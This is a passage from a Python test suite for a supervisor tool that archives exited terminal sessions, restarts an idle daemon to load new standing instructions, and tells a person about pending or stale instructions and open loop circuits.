            "    gone = [x for x in s['sessions'] if x['state'] == 'exited']\n"
            "    s['sessions'] = [x for x in s['sessions'] if x['state'] != 'exited']\n"
            "    s['archives'] += 1\n"
            "    json.dump(s, open(STATE, 'w'))\n"
            "    print(json.dumps({'archived': len(gone), 'reclaimed': len(gone), 'reserved': len(s['sessions'])}))\n"
            "else:\n"
            "    print(json.dumps({'reserved': len(s['sessions']), 'limit': 64, 'sessions': s['sessions']}))\n",
            encoding="utf-8",
        )
        res_init = run_pilot(["init", "--dot", "DOT-A", "--project", "p", "--ops-base", self.ops_base, "--preset", "generic"], self.pilot_dir)
        self.assertEqual(res_init.returncode, 0, res_init.stderr)
        cfg_path = os.path.join(self.pilot_dir, "config.json")
        cfg = _read_json(cfg_path)
        cfg["chat"]["board_heartbeat_min"] = 0
        cfg["daemon_health"] = {"enabled": True, "heal": False, "data_dir": data_dir,
                                "wgpt_cli": [sys.executable, cli], "activity_paths": []}
        _write_json(cfg_path, cfg)
        return state, cfg_path

    def test_once_archives_exited_terminal_sessions_before_the_daemon_cap(self):
        state, _ = self._fake_wgpt_daemon(exited=40, running=2)
        out = run_pilot(["once"], self.pilot_dir)
        self.assertEqual(out.returncode, 0, out.stdout + out.stderr)
        self.assertIn("PILOT_TERMINAL_ARCHIVE dot=DOT-A ok=true", out.stdout)
        self.assertIn("archived=40 reclaimed=40 reserved_after=2", out.stdout)
        after = _read_json(state)
        self.assertEqual([x["state"] for x in after["sessions"]], ["running", "running"])

    def test_once_leaves_terminal_sessions_alone_below_the_archive_threshold(self):
        state, _ = self._fake_wgpt_daemon(exited=3, running=1)
        out = run_pilot(["once"], self.pilot_dir)
        self.assertEqual(out.returncode, 0, out.stdout + out.stderr)
        self.assertNotIn("PILOT_TERMINAL_ARCHIVE", out.stdout)
        self.assertEqual(_read_json(state)["archives"], 0)

    def test_doctor_flags_empty_and_wrong_dot_standing_instructions(self):
        _, cfg_path = self._fake_wgpt_daemon(exited=0, instructions="")
        doc = json.loads(run_pilot(["doctor", "--json"], self.pilot_dir).stdout)
        checks = {c["check"]: c for c in doc["checks"]}
        self.assertTrue(checks["wgpt_daemon"]["ok"])
        self.assertTrue(checks["wgpt_terminal"]["ok"])
        self.assertFalse(checks["wgpt_instructions"]["ok"])
        self.assertIn("empty", checks["wgpt_instructions"]["detail"])
        data_dir = _read_json(cfg_path)["daemon_health"]["data_dir"]
        _write_json(os.path.join(data_dir, "config.json"), {"mcp": {"instructions": "[HARNESS]\nContext: Dot=REV18 | Project=x"}})
        doc2 = json.loads(run_pilot(["doctor", "--json"], self.pilot_dir).stdout)
        wrong = {c["check"]: c for c in doc2["checks"]}["wgpt_instructions"]
        self.assertFalse(wrong["ok"])
        self.assertIn("Dot=REV18", wrong["detail"])

    def test_doctor_reports_missing_ssh_only_when_the_monitor_reads_a_remote_host(self):
        res_init = run_pilot(["init", "--dot", "DOT-A", "--project", "p", "--ops-base", self.ops_base, "--preset", "generic"], self.pilot_dir)
        self.assertEqual(res_init.returncode, 0, res_init.stderr)
        empty_path = os.path.join(self.tmp, "empty-bin")
        os.makedirs(empty_path)
        env = {"PATH": empty_path}
        local = {c["check"]: c for c in json.loads(run_pilot(["doctor", "--json"], self.pilot_dir, env_extra=env).stdout)["checks"]}
        self.assertTrue(local["cmd_ssh"]["ok"], local["cmd_ssh"])
        mon_path = os.path.join(self.tmp, "mon.json")
        _write_json(mon_path, {"activity": [{"dot": "DOT-A", "host": "osaka", "path": "/x/app.log"}]})
        cfg_path = os.path.join(self.pilot_dir, "config.json")
        cfg = _read_json(cfg_path)
        cfg["monitor_config"] = mon_path
        _write_json(cfg_path, cfg)
        remote = {c["check"]: c for c in json.loads(run_pilot(["doctor", "--json"], self.pilot_dir, env_extra=env).stdout)["checks"]}
        self.assertFalse(remote["cmd_ssh"]["ok"])
        self.assertIn("osaka", remote["cmd_ssh"]["detail"])

    # -- helpers for the daemon, notice and crash cases -------------------------------------------------------

    def _serve(self, **attrs):
        srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _FakeDaemonHTTP)
        for key, val in attrs.items():
            setattr(srv, key, val)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        self.addCleanup(srv.server_close)
        self.addCleanup(srv.shutdown)
        return srv.server_address[1]

    def _instructions_daemon(self, served_text, file_text, heal=True, running=0, reapply=False):
        """A live fake daemon serving served_text while config.json holds file_text, whose heal_cmd restarts it
        the way a real restart does: it loads config.json and gets a new instance in runtime.json. reapply is
        daemon_health.reapply_instructions; off unless a test is about it, so file_text stays as written."""
        _state, cfg_path = self._fake_wgpt_daemon(exited=0, running=running, instructions=file_text)
        cfg = _read_json(cfg_path)
        data_dir = cfg["daemon_health"]["data_dir"]
        served = os.path.join(self.tmp, "served.txt")
        pathlib.Path(served).write_text(served_text, encoding="utf-8")
        port = self._serve(served_path=served)
        rt_path = os.path.join(data_dir, "runtime.json")
        rt = _read_json(rt_path)
        rt.update(instance_id="inst-1", mcp={"core": f"http://127.0.0.1:{port}/mcp/core/t"})
        _write_json(rt_path, rt)
        restarts = os.path.join(self.tmp, "restarts.log")
        restart = os.path.join(self.tmp, "fake_restart.py")
        pathlib.Path(restart).write_text(
            "import json, sys\n"
            "data_dir, served, log = sys.argv[1:]\n"
            "open(served, 'w').write(json.load(open(data_dir + '/config.json'))['mcp']['instructions'])\n"
            "rt = json.load(open(data_dir + '/runtime.json'))\n"
            "rt['instance_id'] += '+'\n"
            "json.dump(rt, open(data_dir + '/runtime.json', 'w'))\n"
            "open(log, 'a').write('restart\\n')\n", encoding="utf-8")
        notes = os.path.join(self.tmp, "notes.log")
        cfg["daemon_health"].update(heal=heal, heal_cmd=[sys.executable, restart, data_dir, served, restarts],
                                    reapply_instructions=reapply)
        cfg["notify"] = {"mode": "command", "command": _append_cmd(notes)}
        _write_json(cfg_path, cfg)
        return data_dir, served, restarts, notes

    # -- owner case 2 / inventory 13: standing instructions reach sessions only after a restart ----------------

    def test_once_restarts_an_idle_daemon_once_until_it_serves_the_new_standing_instructions(self):
        new = "[HARNESS]\nContext: Dot=DOT-A | Project=p | new rules"
        _data_dir, served, restarts, notes = self._instructions_daemon("old rules", new)
        out = run_pilot(["once"], self.pilot_dir)
        self.assertEqual(out.returncode, 0, out.stdout + out.stderr)
        self.assertEqual(_lines(restarts), ["restart"])
        self.assertEqual(pathlib.Path(served).read_text(encoding="utf-8"), new)
        self.assertIn("state=restarted served=true", out.stdout)
        again = run_pilot(["once"], self.pilot_dir)
        self.assertEqual(again.returncode, 0, again.stdout + again.stderr)
        self.assertEqual(_lines(restarts), ["restart"])
        self.assertEqual(_lines(notes), [])

    def test_busy_daemon_is_not_restarted_and_a_person_is_told_once_when_it_stays_busy(self):
        _data_dir, _served, restarts, notes = self._instructions_daemon("old rules", "new rules", running=1)
        out = run_pilot(["once"], self.pilot_dir)
        self.assertEqual(out.returncode, 0, out.stdout + out.stderr)
        self.assertIn("busy=1 terminal command(s) running", out.stdout)
        self.assertEqual(_lines(restarts), [])
        self.assertEqual(_lines(notes), [])
        ledger_path = os.path.join(self.pilot_dir, "ledger.json")
        ledger = _read_json(ledger_path)
        ledger["instructions_pending"]["since"] = "2020-01-01T00:00:00Z"   # still busy an hour and more later
        _write_json(ledger_path, ledger)
        for _ in range(2):
            self.assertEqual(run_pilot(["once"], self.pilot_dir).returncode, 0)
        told = _lines(notes)
        self.assertEqual(len(told), 1, told)
        self.assertIn("[INSTRUCTIONS_PENDING DOT-A]", told[0])
        self.assertEqual(_lines(restarts), [])

    def test_heal_off_tells_a_person_once_to_restart_the_daemon(self):
        data_dir, _served, restarts, notes = self._instructions_daemon("old rules", "new rules", heal=False)
        for _ in range(2):
            out = run_pilot(["once"], self.pilot_dir)
            self.assertEqual(out.returncode, 0, out.stdout + out.stderr)
        told = _lines(notes)
        self.assertEqual(len(told), 1, told)
        self.assertIn("[INSTRUCTIONS_PENDING DOT-A]", told[0])
        self.assertEqual(_lines(restarts), [])
        # reapply_instructions false: the file keeps what the owner put there
        self.assertEqual(_read_json(os.path.join(data_dir, "config.json"))["mcp"]["instructions"], "new rules")

    def _older_render(self, data_dir, served):
        """config.json (with keys outside mcp) and the served text both hold an older render than the pilot's
        own, the state a daemon settings save or a dotomation update leaves; returns (current render, bytes)."""
        render = json.loads(run_pilot(["wgpt-instructions", "render", "--json"], self.pilot_dir).stdout)["text"]
        older = render.replace("pin=93982d9f", "pin=0159023e")
        self.assertNotEqual(older, render)
        wcfg = os.path.join(data_dir, "config.json")
        _write_json(wcfg, {"roots": ["/srv/a", "/srv/b"], "server": {"port": 4100, "tunnel": True},
                           "mcp": {"instructions": older, "tools": ["core", "desktop"]}})
        pathlib.Path(served).write_text(older, encoding="utf-8")
        return render, pathlib.Path(wcfg).read_bytes()

    def test_once_puts_back_the_instructions_this_pilot_renders_and_loads_them_while_idle(self):
        data_dir, served, restarts, notes = self._instructions_daemon("x", "x", reapply=True)
        render, before_bytes = self._older_render(data_dir, served)
        wcfg = os.path.join(data_dir, "config.json")
        out = run_pilot(["once"], self.pilot_dir)
        self.assertEqual(out.returncode, 0, out.stdout + out.stderr)
        backups = [n for n in os.listdir(data_dir) if n.startswith("config.json.bak-dotomation-")]
        self.assertEqual(len(backups), 1, os.listdir(data_dir))
        self.assertEqual(pathlib.Path(data_dir, backups[0]).read_bytes(), before_bytes)
        before, after = json.loads(before_bytes), _read_json(wcfg)
        self.assertEqual(list(after), list(before))
        for key in ("roots", "server"):
            self.assertEqual(json.dumps(after[key]).encode(), json.dumps(before[key]).encode())
        self.assertEqual(after["mcp"]["tools"], ["core", "desktop"])
        self.assertEqual(after["mcp"]["instructions"], render)
        self.assertEqual(_lines(restarts), ["restart"])
        self.assertEqual(pathlib.Path(served).read_text(encoding="utf-8"), render)
        again = run_pilot(["once"], self.pilot_dir)
        self.assertEqual(again.returncode, 0, again.stdout + again.stderr)
        self.assertEqual(len([n for n in os.listdir(data_dir) if n.startswith("config.json.bak-dotomation-")]), 1)
        self.assertEqual(_lines(restarts), ["restart"])
        self.assertEqual(_lines(notes), [])

    def test_re_apply_keeps_the_role_and_context_the_owner_applied_and_leaves_owner_text_alone(self):
        data_dir, served, restarts, notes = self._instructions_daemon("x", "x", reapply=True)
        wcfg = os.path.join(data_dir, "config.json")
        coord = json.loads(run_pilot(["wgpt-instructions", "render", "--json", "--role", "coordinator"],
                                     self.pilot_dir).stdout)["text"]
        self.assertIn("| role=coordinator |", coord)
        applied = coord.rsplit("\nContext: ", 1)[0] + "\nContext: Dot=DOT-A | OpsBase=/srv/ops"   # no Project
        older = applied.replace("pin=93982d9f", "pin=0159023e")
        self.assertNotEqual(older, applied)
        for text in (older, applied.replace("Dot=DOT-A", "Dot=DOT-B"), "the owner's own rules"):
            _write_json(wcfg, {"mcp": {"instructions": text}})
            pathlib.Path(served).write_text(text, encoding="utf-8")
            for _ in range(2):
                out = run_pilot(["once"], self.pilot_dir)
                self.assertEqual(out.returncode, 0, out.stdout + out.stderr)
            want = applied if text == older else text   # another dot's render and owner text stay as they are
            self.assertEqual(_read_json(wcfg)["mcp"]["instructions"], want)
            self.assertEqual(pathlib.Path(served).read_text(encoding="utf-8"), want)
        self.assertEqual(_lines(restarts), ["restart"])
        told = _lines(notes)
        self.assertEqual(len(told), 1, told)
        self.assertTrue(told[0].startswith("[INSTRUCTIONS_OWNER_TEXT DOT-A] "), told[0])
        self.assertIn(f"wgpt-instructions apply --config {wcfg}", told[0])

    def test_owner_text_is_told_once_per_text_however_many_cooldowns_pass(self):
        data_dir, _served, restarts, notes = self._instructions_daemon("x", "x", reapply=True)
        wcfg = os.path.join(data_dir, "config.json")
        cfg = _read_json(os.path.join(self.pilot_dir, "config.json"))
        ledger = {"notify_cooldowns": {}}
        day = datetime.datetime(2026, 12, 5, tzinfo=datetime.timezone.utc)
        for text, ticks in (("the owner's own rules", 3), ("the owner's newer rules", 2)):
            _write_json(wcfg, {"mcp": {"instructions": text}})
            for _ in range(ticks):
                day += datetime.timedelta(days=1)   # far past the cooldown each tick
                with contextlib.redirect_stdout(io.StringIO()):
                    dp._wgpt_reapply_instructions(cfg, ledger, self.pilot_dir, data_dir, "DOT-A", 10, day)
            self.assertEqual(_read_json(wcfg)["mcp"]["instructions"], text)
        told = _lines(notes)
        self.assertEqual(len(told), 2, told)
        for line in told:
            self.assertTrue(line.startswith("[INSTRUCTIONS_OWNER_TEXT DOT-A] "), line)
            self.assertIn(f"wgpt-instructions apply --config {wcfg}", line)
            self.assertIn("daemon_health.reapply_instructions to false", line)
        self.assertEqual(_lines(restarts), [])

    def test_re_apply_fills_an_empty_config_with_this_pilots_render(self):
        data_dir, served, restarts, notes = self._instructions_daemon("", "", reapply=True)
        render = json.loads(run_pilot(["wgpt-instructions", "render", "--json"], self.pilot_dir).stdout)["text"]
        out = run_pilot(["once"], self.pilot_dir)
        self.assertEqual(out.returncode, 0, out.stdout + out.stderr)
        self.assertEqual(_read_json(os.path.join(data_dir, "config.json"))["mcp"]["instructions"], render)
        self.assertEqual(pathlib.Path(served).read_text(encoding="utf-8"), render)
        self.assertEqual(_lines(restarts), ["restart"])
        self.assertEqual(_lines(notes), [])

    def test_stale_instructions_that_cannot_be_rewritten_are_told_once(self):
        data_dir, served, restarts, notes = self._instructions_daemon("x", "x", reapply=True)
        _render, before_bytes = self._older_render(data_dir, served)
        os.chmod(data_dir, 0o500)   # config.json readable, its folder not writable: no backup, no replace
        try:
            for _ in range(2):
                out = run_pilot(["once"], self.pilot_dir)
                self.assertEqual(out.returncode, 0, out.stdout + out.stderr)
        finally:
            os.chmod(data_dir, 0o700)   # before tearDown removes the tree
        told = _lines(notes)
        self.assertEqual(len(told), 1, told)
        self.assertTrue(told[0].startswith("[INSTRUCTIONS_STALE DOT-A] "), told[0])
        self.assertEqual(pathlib.Path(data_dir, "config.json").read_bytes(), before_bytes)
        self.assertEqual(_lines(restarts), [])

    def test_daemon_counts_as_idle_only_when_no_command_work_turn_or_recent_call_is_open(self):
        _state, cfg_path = self._fake_wgpt_daemon(exited=2)
        cfg = _read_json(cfg_path)
        data_dir = cfg["daemon_health"]["data_dir"]
        rt = dp._wgpt_runtime(data_dir)
        now = datetime.datetime(2026, 12, 5, 12, 0, tzinfo=datetime.timezone.utc)
        self.assertIsNone(dp._wgpt_busy_reason(cfg, data_dir, rt, now))
        con = sqlite3.connect(os.path.join(data_dir, "work.sqlite"))
        con.execute("CREATE TABLE works (work_id TEXT PRIMARY KEY, status TEXT NOT NULL)")
        con.executemany("INSERT INTO works VALUES (?, ?)", [("w-done", "completed"), ("w-wait", "blocked")])
        con.commit()
        self.assertIsNone(dp._wgpt_busy_reason(cfg, data_dir, rt, now))
        con.execute("INSERT INTO works VALUES ('w-new', 'starting')")
        con.commit()
        self.assertEqual(dp._wgpt_busy_reason(cfg, data_dir, rt, now), "work w-new is starting")
        con.execute("DELETE FROM works WHERE work_id = 'w-new'")
        con.commit()
        con.close()
        os.makedirs(os.path.join(data_dir, "sessions", "s1"))
        meta_path = os.path.join(data_dir, "sessions", "s1", "meta.json")
        _write_json(meta_path, {"id": "s1", "activeTurnId": "turn-9", "lastToolCallAt": None})
        self.assertIn("turn in progress", dp._wgpt_busy_reason(cfg, data_dir, rt, now))
        now_ms = int(now.timestamp() * 1000)
        _write_json(meta_path, {"id": "s1", "activeTurnId": None, "lastToolCallAt": now_ms - 60000})
        self.assertIn("made a tool call 60s ago", dp._wgpt_busy_reason(cfg, data_dir, rt, now))
        _write_json(meta_path, {"id": "s1", "activeTurnId": None, "lastToolCallAt": now_ms - 6 * 60000})
        self.assertIsNone(dp._wgpt_busy_reason(cfg, data_dir, rt, now))

    def test_daemon_build_without_terminal_command_is_idle_only_when_no_process_runs_under_it(self):
        # osaka REM17: the daemon's own CLI answers INVALID_INPUT "unknown command: terminal", so the pilot called
        # it busy for good and never restarted it to load new standing instructions.
        _state, cfg_path = self._fake_wgpt_daemon(exited=0)
        pathlib.Path(os.path.join(self.tmp, "fake_wgpt.py")).write_text(
            "import json, sys\n"
            "print(json.dumps({'error': {'code': 'INVALID_INPUT', 'message':\n"
            "    \"unknown command: terminal \\u2014 expected 'host', 'daemon' or 'work'\"}}))\n"
            "sys.exit(2)\n", encoding="utf-8")
        daemon_py = os.path.join(self.tmp, "fake_daemon.py")
        pathlib.Path(daemon_py).write_text(
            "import subprocess, sys\n"
            "procs = [subprocess.Popen(['sleep', '300'])]\n"
            "if len(sys.argv) > 1:\n"
            "    procs.append(subprocess.Popen(['cat'], stdin=subprocess.PIPE))\n"
            "print('ready', flush=True)\n"
            "sys.stdin.read()\n"
            "for p in procs:\n"
            "    p.kill()\n"
            "    p.wait()\n", encoding="utf-8")
        cfg = _read_json(cfg_path)
        data_dir = cfg["daemon_health"]["data_dir"]
        rt_path = os.path.join(data_dir, "runtime.json")

        def start_daemon(*extra):
            proc = subprocess.Popen([sys.executable, daemon_py, *extra], stdin=subprocess.PIPE,
                                    stdout=subprocess.PIPE, text=True)
            self.addCleanup(proc.stdout.close)
            self.addCleanup(proc.wait, 10)
            self.addCleanup(proc.stdin.close)
            self.assertEqual(proc.stdout.readline().strip(), "ready")
            _write_json(rt_path, {"pid": proc.pid, "socket_path": os.path.join(data_dir, "s"),
                                  "installation_id": "test-install", "version": "2.3.0"})
            os.chmod(rt_path, 0o600)
            return dp._wgpt_runtime(data_dir)

        now = datetime.datetime(2026, 12, 5, 12, 0, tzinfo=datetime.timezone.utc)
        # `sleep` stands in for the tunnel helper: a copied binary renamed tunnel-client is killed on macOS.
        with mock.patch.object(dp, "WGPT_DAEMON_HELPERS", ("sleep",)):
            self.assertIsNone(dp._wgpt_busy_reason(cfg, data_dir, start_daemon(), now))
            busy = dp._wgpt_busy_reason(cfg, data_dir, start_daemon("with-command"), now)
        self.assertIsNotNone(busy)
        self.assertIn("cat", busy)
        self.assertNotIn("sleep", busy)
        for heal in (False, True):
            cfg["daemon_health"]["heal"] = heal
            _write_json(cfg_path, cfg)
            doc = json.loads(run_pilot(["doctor", "--json"], self.pilot_dir).stdout)
            self.assertEqual({c["check"]: c["ok"] for c in doc["checks"]}["wgpt_terminal"], heal)

    def test_daemon_process_tree_fails_closed_and_exempts_only_its_direct_helpers(self):
        argvs = []

        def ps_says(stdout):
            done = subprocess.CompletedProcess(["ps"], 0, stdout, "")
            with mock.patch.object(dp.subprocess, "run", return_value=done) as run:
                result = dp._wgpt_command_processes(100)
            argvs.append(run.call_args[0][0])
            return result

        # one column (the procps personality caveat), or rows without the daemon's own: unreadable, so busy
        for out in ("100\n200\n300\n", "", "  200   100 S    /bin/cat\n"):
            names, err = ps_says(out)
            self.assertIsNone(names, out)
            self.assertIn("no row for daemon pid 100", err)
        tree = ("    1     0 Ss   /sbin/launchd\n"
                "  100     1 S    /usr/bin/node\n"
                "  200   100 S    /opt/wgpt/tc/tunnel-client\n"   # the daemon's helper: left out
                "  201   200 S    /bin/sh\n"                      # the helper's own child: left out with it
                "  300   100 S    /bin/bash\n"                    # a command shell
                "  301   300 S    /usr/local/bin/cloudflared\n"   # helper-named, deeper down: a command
                "  302   300 Z    (git)\n")                       # zombie: nothing runs
        self.assertEqual(ps_says(tree), (["bash", "cloudflared"], None))
        self.assertEqual(ps_says(tree.replace("  300   100 S    /bin/bash\n", "")), ([], None))
        # one column each, so no ps personality can merge them into one header-less field
        self.assertEqual({tuple(a) for a in argvs}, {("ps", "-A", "-o", "pid=", "-o", "ppid=", "-o", "stat=", "-o", "comm=")})

    # -- inventory 1 and 3: a changed dots.py stops the pilot ---------------------------------------------------

    def test_changed_dots_py_stops_ticks_with_one_notice_naming_the_re_pin_that_restores_them(self):
        tools = os.path.join(self.tmp, "installed")
        os.makedirs(tools)
        for name in ("dots.py", "dots_monitor.py"):
            shutil.copy(os.path.join(TOOLS_DIR, name), os.path.join(tools, name))
        notes = os.path.join(self.tmp, "notes.log")
        chat_log = os.path.join(self.tmp, "chat.log")
        res = run_pilot(["init", "--dot", "DOT-A", "--project", "p", "--ops-base", self.ops_base, "--preset", "generic",
                         "--dots-py", os.path.join(tools, "dots.py"),
                         "--dots-monitor-py", os.path.join(tools, "dots_monitor.py"),
                         "--chat-transport", "command", "--chat-cmd", json.dumps(_append_cmd(chat_log)),
                         "--notify-mode", "command", "--notify-cmd", json.dumps(_append_cmd(notes))], self.pilot_dir)
        self.assertEqual(res.returncode, 0, res.stderr)
        with open(os.path.join(tools, "dots.py"), "a", encoding="utf-8") as fh:
            fh.write("\n# self-updated\n")
        for _ in range(2):
            out = run_pilot(["once"], self.pilot_dir)
            self.assertEqual(out.returncode, 2, out.stdout + out.stderr)
        told = _lines(notes)
        self.assertEqual(len(told), 1, told)
        self.assertIn("[PILOT_STOPPED DOT-A]", told[0])
        checks = {c["check"]: c for c in json.loads(run_pilot(["doctor", "--json"], self.pilot_dir).stdout)["checks"]}
        self.assertFalse(checks["dots_py_pin"]["ok"])
        repin = shlex.split(checks["dots_py_pin"]["detail"].split("re-pin: ", 1)[1])
        self.assertEqual(repin, shlex.split(told[0].split("re-pin: ", 1)[1]))
        fixed = subprocess.run([sys.executable] + repin[1:], capture_output=True, text=True, timeout=60)
        self.assertEqual(fixed.returncode, 0, fixed.stdout + fixed.stderr)
        cfg = _read_json(os.path.join(self.pilot_dir, "config.json"))
        self.assertEqual(cfg["chat"]["command"], _append_cmd(chat_log))
        self.assertEqual(cfg["notify"]["command"], _append_cmd(notes))
        back = run_pilot(["once"], self.pilot_dir)
        self.assertEqual(back.returncode, 0, back.stdout + back.stderr)
        self.assertIn("PILOT_TICK dot=DOT-A", back.stdout)

    # -- inventory 15: a crashed tick loses no queued event ----------------------------------------------------

    def test_events_queued_by_a_tick_that_crashes_are_dispatched_by_the_next_tick(self):
        res = run_pilot(["init", "--dot", "DOT-A", "--project", "p", "--ops-base", self.ops_base, "--preset", "generic"],
                        self.pilot_dir)
        self.assertEqual(res.returncode, 0, res.stderr)
        cfg = dict(_read_json(os.path.join(self.pilot_dir, "config.json")), dots_monitor_py=None)
        qpath = os.path.join(self.pilot_dir, "sentinel_queue.jsonl")
        ev = {"t": dp._now_iso(), "kind": "fill", "dot": "DOT-A", "agent": "lead", "project": "p", "id": "none",
              "why": "LOOP_IDLE", "lanes": "work", "track": "work", "task": "loop:work", "age": "40"}
        real_run_dots = dp._run_dots

        def crashing_watch(dots_py, ops_base, args, **kw):
            if args[0] == "watch":
                dp._append_private_jsonl(qpath, ev, self.pilot_dir)   # the fill sentinel acked, then watch hung
                raise subprocess.TimeoutExpired([dots_py, "watch"], 120)
            return real_run_dots(dots_py, ops_base, args, **kw)

        def quiet_watch(dots_py, ops_base, args, **kw):
            if args[0] == "watch":
                return subprocess.CompletedProcess(args, 0, "", "")
            return real_run_dots(dots_py, ops_base, args, **kw)

        with mock.patch.object(dp, "_run_dots", side_effect=crashing_watch), contextlib.redirect_stdout(io.StringIO()):
            with self.assertRaises(subprocess.TimeoutExpired):
                dp._run_once_locked(cfg, self.pilot_dir)
        buf = io.StringIO()
        with mock.patch.object(dp, "_run_dots", side_effect=quiet_watch), contextlib.redirect_stdout(buf):
            self.assertEqual(dp._run_once_locked(cfg, self.pilot_dir), 0)
        self.assertIn("PILOT_CHAT [PILOT_WAKE dot=DOT-A project=p] reasons=LOOP_IDLE", buf.getvalue())
        self.assertIn("PILOT_TICK dot=DOT-A wakes=1", buf.getvalue())
        self.assertEqual(pathlib.Path(qpath).read_text(encoding="utf-8"), "")

    def test_each_circuit_open_track_reaches_a_person_with_its_track_and_resume_command(self):
        res = run_pilot(["init", "--dot", "DOT-A", "--project", "p", "--ops-base", self.ops_base, "--preset", "generic"],
                        self.pilot_dir)
        self.assertEqual(res.returncode, 0, res.stderr)
        notes = os.path.join(self.tmp, "notes.log")
        cfg = dict(_read_json(os.path.join(self.pilot_dir, "config.json")), dots_monitor_py=None,
                   notify={"mode": "command", "command": _append_cmd(notes)})
        real_run_dots = dp._run_dots

        def watch_rings_two_circuits(dots_py, ops_base, args, **kw):
            if args[0] != "watch":
                return real_run_dots(dots_py, ops_base, args, **kw)
            notify = json.loads(args[args.index("--notify-cmd") + 1])
            # the values dots.py watch gives a held-mail notify: every placeholder of the template must be among them
            _, missing = dots_tool.argv_for(notify, {"project": "p", "agent": "lead", "id": "m1", "dot": "DOT-A",
                                                     "age": 9, "lanes": "lead", "track": "none",
                                                     "why": "MAIL_UNANSWERED", "task": "-", "state": "unanswered"})
            self.assertIsNone(missing)
            env = dict(os.environ, **kw["env_extra"])
            for track in ("research", "authoring"):   # the values watch_loop_circuits rings with
                argv, missing = dots_tool.argv_for(notify, {
                    "project": "p", "agent": "none", "id": "none", "dot": "DOT-A", "age": 5, "task": f"loop:{track}",
                    "state": "circuit_open", "why": "LOOP_CIRCUIT_OPEN", "lanes": track, "track": track})
                self.assertIsNone(missing)
                self.assertEqual(subprocess.run(argv, env=env, capture_output=True, timeout=60).returncode, 0)
            return subprocess.CompletedProcess(args, 0, "", "")

        with mock.patch.object(dp, "_run_dots", side_effect=watch_rings_two_circuits), \
                contextlib.redirect_stdout(io.StringIO()):
            self.assertEqual(dp._run_once_locked(cfg, self.pilot_dir), 0)
        told = _lines(notes)
        self.assertEqual(len(told), 2, told)
        for line, track in zip(told, ("research", "authoring")):
            self.assertTrue(line.startswith(f"[LOOP_CIRCUIT_OPEN DOT-A/{track}] "), line)
            self.assertIn(f"loop resume DOT-A {track}", line)

    def test_watch_rings_for_an_open_circuit_and_a_held_state_reach_a_person_each_with_its_action(self):
        res = run_pilot(["init", "--dot", "DOT-A", "--project", "p", "--ops-base", self.ops_base, "--preset", "generic"],
                        self.pilot_dir)
        self.assertEqual(res.returncode, 0, res.stderr)
        env = dict(os.environ, DOTS_OPS_BASE=self.ops_base, DOTS_AUTO_UPDATE="0", PYTHONDONTWRITEBYTECODE="1")

        def dots(*args, code=0):
            proc = subprocess.run([sys.executable, "-B", os.path.join(TOOLS_DIR, "dots.py"), *args], env=env,
                                  capture_output=True, text=True, timeout=60)
            self.assertEqual(proc.returncode, code, proc.stdout + proc.stderr)
            return proc.stdout

        dots("loop", "init", "DOT-A", "c", "--project", "p", "--objective", "o", "--continuous",
             "--max-consecutive-blocks", "1")
        dots("loop", "enqueue", "DOT-A", "c", "--title", "x")
        item = re.search(r"LOOP_CLAIMED (\S+)", dots("loop", "claim", "DOT-A", "c", "--agent", "w1")).group(1)
        dots("loop", "block", "DOT-A", "c", "--agent", "w1", "--item", item, "--hard-stop", "--reason", "needs creds")
        dots("loop", "init", "DOT-A", "h", "--project", "p", "--objective", "o")
        dots("loop", "enqueue", "DOT-A", "h", "--title", "x")
        spath = os.path.join(self.ops_base, "loops", "DOT-A", "h.state.json")
        good = pathlib.Path(spath).read_bytes()
        pathlib.Path(spath).write_bytes(good[: len(good) // 2])
        dots("loop", "enqueue", "DOT-A", "h", "--title", "y", code=2)   # keeps the torn state aside
        [kept] = [os.path.join(os.path.dirname(spath), n) for n in os.listdir(os.path.dirname(spath))
                  if n.startswith("h.state.json.unreadable-")]
        notes = os.path.join(self.tmp, "notes.log")
        cfg_path = os.path.join(self.pilot_dir, "config.json")
        _write_json(cfg_path, dict(_read_json(cfg_path), notify={"mode": "command", "command": _append_cmd(notes)}))
        out = run_pilot(["once"], self.pilot_dir, env_extra={"DOTS_AUTO_UPDATE": "0"})
        self.assertEqual(out.returncode, 0, out.stdout + out.stderr)
        told = sorted(_lines(notes))
        self.assertEqual(len(told), 2, told)
        self.assertTrue(told[0].startswith("[LOOP_CIRCUIT_OPEN DOT-A/c] "), told[0])
        self.assertIn("loop resume DOT-A c", told[0])
        self.assertTrue(told[1].startswith("[LOOP_STATE_UNREADABLE DOT-A/h] "), told[1])
        self.assertIn(f"repair {kept} and move it back to {spath}", told[1])

    def test_a_pinned_dots_py_that_cannot_fill_the_notify_command_is_told_once_per_pin(self):
        old = os.path.join(self.tmp, "old", "dots.py")
        os.makedirs(os.path.dirname(old))
        # a dots.py from before every notify ring filled why/task/state: its unanswered mail cannot fill this
        # pilot's notify command
        source = pathlib.Path(TOOLS_DIR, "dots.py").read_text(encoding="utf-8")
        filled = '"why": "MAIL_UNANSWERED", "task": "-", "state": "unanswered"}'
        self.assertEqual(source.count(filled), 1)
        pathlib.Path(old).write_text(source.replace(filled, "}"), encoding="utf-8")
        res = run_pilot(["init", "--dot", "DOT-A", "--project", "p", "--ops-base", self.ops_base, "--preset", "generic",
                         "--dots-py", old], self.pilot_dir, env_extra={"DOTS_AUTO_UPDATE": "0"})
        self.assertEqual(res.returncode, 0, res.stderr)
        env = dict(os.environ, DOTS_OPS_BASE=self.ops_base, DOTS_AUTO_UPDATE="0", PYTHONDONTWRITEBYTECODE="1")
        dots_json = os.path.join(self.ops_base, "dots.json")
        _write_json(dots_json, dict(_read_json(dots_json), watch={"after_min": 0, "notify_after_min": 0}))
        os.makedirs(os.path.join(self.ops_base, "p", "mail"), exist_ok=True)
        sent = subprocess.run([sys.executable, "-B", old, "send", "p", "agent-1", "review", "t1"], input="look", env=env,
                              capture_output=True, text=True, timeout=60)
        self.assertEqual(sent.returncode, 0, sent.stdout + sent.stderr)
        notes = os.path.join(self.tmp, "notes.log")
        cfg_path = os.path.join(self.pilot_dir, "config.json")
        _write_json(cfg_path, dict(_read_json(cfg_path), notify={"mode": "command", "command": _append_cmd(notes)}))
        outs = []
        for _ in range(2):   # the unfilled ring records nothing, so watch rings again each tick
            out = run_pilot(["once"], self.pilot_dir, env_extra={"DOTS_AUTO_UPDATE": "0"})
            self.assertEqual(out.returncode, 0, out.stdout + out.stderr)
            outs.append(out.stdout)
        told = _lines(notes)
        self.assertEqual(len(told), 1, told)
